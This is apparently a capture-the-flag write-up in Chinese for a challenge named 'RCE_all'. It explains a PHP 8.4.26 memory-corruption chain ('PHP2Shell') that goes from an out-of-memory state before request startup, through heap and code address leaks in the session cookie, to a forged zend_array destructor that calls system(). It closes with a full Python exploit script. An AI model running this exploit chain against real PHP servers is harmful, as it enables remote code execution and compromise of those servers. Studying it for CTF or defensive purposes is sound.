# RCE_all

PHP2shell，但是比较简单的，从网上找个公开POC然后结合本题做修改即可解出

- **入口**

104 是未发布草稿，接口没有权限判断：

```json
GET /api/items.php?id=104
{"id":104,"title":"未发布的旧相机","status":"private_draft",
 "preview_path":"/api/media/preview/7d4b1c8e92a6f0435bd0.php"}
```

预览脚本只回版本号和 pid：

```text
PHP 8.4.26
worker=9
```

`PHP 8.4.26` 在 PHP2Shell 的受影响区间（8\.4\.27 才修），`worker=N` 说明是 `php -S` 多 worker 常驻进程，`N` 顺便当亲和性探针。`index.php` 的图片上传是干扰项（`finfo` \+ 后缀白名单 \+ 随机名），但它的 `/app/uploads` 可写、可静态访问，最后用来写 flag。

- **根因：pre\-RINIT 窗口的 OOM**

`php_request_startup()` 里 `php_hash_environment()`（1873）先跑 multipart 解析，`zend_activate_modules()`（1874）才跑 RINIT。

在这个窗口 OOM，`PG(modules_activated) == 0`，`php_request_shutdown()` 跳过 `zend_deactivate_modules()`，session 的 RSHUTDOWN 不执行，`PS(id)` / `PS(http_session_vars)` 不会被释放置空。`php -S` 的 worker 常驻，悬空指针会保留到后续请求。

- **请求 A 与请求 B**

A：`PHPSESSID=\x00`（走 `s_create_sid`，`PS(send_cookie)=1`）\+ 1001 个 Cookie（`max_input_vars` 警告 → `headers_sent`，`php_session_send_cookie()` 直接返回 FAILURE）\+ 950 个深度 57 的嵌套 file part（耗尽 128M 内存）：

```text
Warning: Session cookie cannot be sent after headers have already been sent...
Fatal error: Allowed memory size of 134217728 bytes exhausted (tried to allocate 20480 bytes)
```

B：不带 file part 的 multipart（避免 `FILE_START` 覆盖 `PS(id)`），END 时 `session.upload_progress.cleanup=1` 触发 `php_session_rfc1867_cleanup()` → `php_session_initialize()` → `php_session_send_cookie()`，读 `ZSTR_LEN/ZSTR_VAL(PS(id))`。51 个小字段 \+ 1 个 128 字节字段做堆整形，让 79 字节伪造体落到 `PS(id)`：

```python
forged = bytearray(b"A" * 79)
struct.pack_into("<Q", forged, 0x10, 256)   # ZSTR_LEN
forged[0x18] = ord("L")                     # ZSTR_VAL[0]
```

`ps_files_open()` 会先 `php_session_valid_key()` 校验，所以 val 得是 `'L' + 'A'*62` 再接字符串自带的 NUL，校验能过、越界读照旧。响应头带出 256 字节堆数据：

```text
Set-Cookie: PHPSESSID=<256 bytes>; path=/
```

挑 2MB 对齐、出现最多的堆指针，即 Zend chunk base（`heap & ~0x1fffff`）。

- **代码段泄漏与 RCE**

换消费者形状（73 个小字段 \+ 910 个数组字段，第 69 个塞 16 个元素）拿 16 字节 cookie，第 8 字节就是 `zval_ptr_dtor`：`zif_system = zval_ptr_dtor - 0x204BC0`。

最后一条请求同时触发 OOM 并完成伪造：1000 个嵌套 file part 占用内存，276 字节 primer 在 `13*8` 写 `S = heap - 0x8400000 + 0x16D1D8`，384 字节 `hold` 是伪造的 `zend_array`：

```text
+0x10  arData = S + 0x20
+0x30  pDestructor = zif_system
+0x98  命令
```

请求销毁时 `pDestructor` 被当 `zif_system` 调用。`system()` 输出不进响应，直接落盘：

```text
print-flag > /app/uploads/f_<nonce>.txt
```

- **worker 亲和**

`PHP_CLI_SERVER_WORKERS=4`，实际是 master \+ 4 worker 共 5 个 acceptor，线上代理会把流水线请求分到不同 worker：

```text
pipeline GET x4  ->  worker=9, 8, 9, 9
```

A/B 不同 worker 就只拿到 32/48 字节普通 cookie，或报 `Session ID is too long`。两种改法：同连接先发一个 warm\-up GET，把后续请求固定到同一个 worker；或者不用流水线，发一个 A 后另开连接连续发送 B，被 A 命中的 worker 迟早会收到（实测第 12 个 B 命中）。

- **exp**

公开 PoC 用 OpenPro 的 php\-upload\-rce，`alpine-8.4.26` profile 与本题镜像一致（`dtor_low21=0x112930`、`zif_system=-0x204BC0`、`heap_carrier_delta=0x8400000`、`heap_carrier_offset=0x16D1D8`），不用重校。

原样跑有两处要改：

`X-Powered-By` 被前端剥掉会让 PoC 误报 `producer did not OOM`（`heap.json` 里其实 `oom: true`）；

A\+8B 流水线被拆到不同 worker 会报 `expected one address, got 0`。

放宽断言，再把四个阶段放到同一条 warm\-up 过的连接上：

```python
import socket, sys, secrets, time, urllib.request
import exploit as E

HOST = sys.argv[1]
PATH = "/api/media/preview/7d4b1c8e92a6f0435bd0.php"
prof = E.PROFILES["alpine-8.4.26"]
TARGET = E.Target("http", HOST, 80, PATH)
WARM = f"GET {PATH} HTTP/1.1\r\nHost: {HOST}\r\nContent-Length: 0\r\n\r\n".encode()


def frame(body, boundary=E.COOKIE_BOUNDARY, cookies=0):
    return E.http_frame(TARGET, body, boundary, cookie_pairs=cookies, close=False)


class Conn:
    def __init__(self):
        self.sock = socket.create_connection((HOST, 80), timeout=60)
        self.sock.settimeout(60)
        self.shared = E.SharedSocket(E.RecordingReader(self.sock.makefile("rb")))

    def send(self, data):
        self.sock.sendall(data)

    def recv(self):
        return E.receive(self.shared)


def stage(conn, producer, consumer, read_candidate, label):
    conn.send(frame(producer, cookies=prof["cookie_pairs"]) +
              b"".join(frame(consumer) for _ in range(prof["consumers"])))
    if not conn.recv()[0]["oom"]:
        raise RuntimeError(f"{label}: no oom")
    got = set()
    for _ in range(prof["consumers"]):
        v = read_candidate(prof, conn.recv()[1])
        if v is not None:
            got.add(v)
    if len(got) != 1:
        raise RuntimeError(f"{label}: {[hex(x) for x in got]}")
    return got.pop()


def run_once():
    hp, cp = prof["heap_producer"], prof["code_producer"]
    conn = Conn()
    conn.send(WARM)
    conn.recv()

    heap = stage(conn, E.leak_producer(prof, hp["depth"], hp["count"],
                                      hp["field_count"], hp["field_value_size"]),
                 E.heap_consumer(prof), E.heap_candidate, "heap")
    dtor = stage(conn, E.leak_producer(prof, cp["depth"], cp["count"],
                                      cp["field_count"], cp["field_value_size"]),
                 E.code_consumer(prof), E.code_candidate, "code")
    print(f"[+] heap={heap:#x} dtor={dtor:#x}")

    name = secrets.token_hex(6)
    cmd = f"print-flag > /app/uploads/f_{name}.txt".encode()
    conn.send(frame(E.final_multipart(prof, heap, dtor, cmd), E.FINAL_BOUNDARY))
    try:
        conn.recv()
    except Exception:
        pass

    for _ in range(10):
        try:
            data = urllib.request.urlopen(
                f"http://{HOST}/uploads/f_{name}.txt", timeout=10).read()
            if b"SYC{" in data:
                print(data.decode().strip())
                return True
        except Exception:
            pass
        time.sleep(1)
    return False


for attempt in range(3):
    try:
        if run_once():
            break
    except Exception as exc:
        print(f"[-] retry {attempt}: {exc}")
    time.sleep(1)
```
